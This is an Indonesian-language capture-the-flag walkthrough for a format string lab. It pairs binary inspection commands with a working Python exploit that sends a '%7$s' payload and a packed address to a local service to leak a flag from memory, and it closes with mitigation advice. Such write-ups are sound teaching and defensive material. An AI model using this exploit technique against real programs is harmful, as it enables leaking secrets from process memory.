# Walkthrough — Format String

1. Mulai lab, mis. target `tcp://127.0.0.1:41241`. Unduh `fmt` untuk analisis lokal.

2. Temukan alamat global:

   ```bash
   chmod +x fmt
   file fmt
   nm fmt | grep flag_buf
   # contoh: 0000000000404060 B flag_buf
   objdump -d -M intel fmt | sed -n '/<main>:/,/^$/p'
   ```

   Di `main`, buffer input berada di `rbp-0x110`; sebelum `printf(buf)` dipanggil, `rsp`
   menunjuk ke awal buffer. Pada pemanggilan `printf`:

   - argumen format variadic ke-1..5 ada di register (`rsi, rdx, rcx, r8, r9`)
   - argumen ke-6 = 8 byte pertama buffer (qword di offset 0)
   - argumen ke-7 = 8 byte di offset 8
   - dan seterusnya.

3. Karena format `%7$s` hanya 4 karakter, tambahkan 4 byte padding agar alamat `flag_buf`
   diletakkan mulai offset 8:

   ```python
   import socket, struct
   flag_buf = 0x404060  # ganti dengan hasil nm fmt
   payload = b"%7$s" + b"A" * 4 + struct.pack("<Q", flag_buf)
   s = socket.create_connection(("127.0.0.1", 41241), timeout=5)
   s.sendall(payload + b"\n")
   s.shutdown(socket.SHUT_WR)
   data = b""
   while True:
       chunk = s.recv(4096)
       if not chunk:
           break
       data += chunk
   print(data.decode("latin-1"))
   ```

   `%7$s` memperlakukan qword di offset 8 sebagai `char *` dan mencetak string di
   `flag_buf`, yaitu `LKS{...}`. Jika indeks meleset di lingkungan lain, coba `%6$s`, `%7$s`,
   `%8$s`, ... dengan padding yang sesuai (ingat: pointer harus 8-byte aligned).

4. Submit flag yang tercetak.

# Catatan

Di lab ini flag disuntikkan via environment `LAB_FLAG` lalu disalin ke `flag_buf`, sehingga
alamat target stabil. Wrapper TCP menjalankan binary untuk setiap koneksi.

# Mitigasi

- Gunakan `printf("%s", buf)` atau `fwrite`/`puts`; jangan pernah menjadikan input pengguna
  sebagai format string.
- Aktifkan peringatan compiler `-Wformat -Wformat-security`, FORTIFY_SOURCE, dan PIE.
- Jangan menyimpan rahasia di environment/global proses yang dapat dibaca lewat memori.
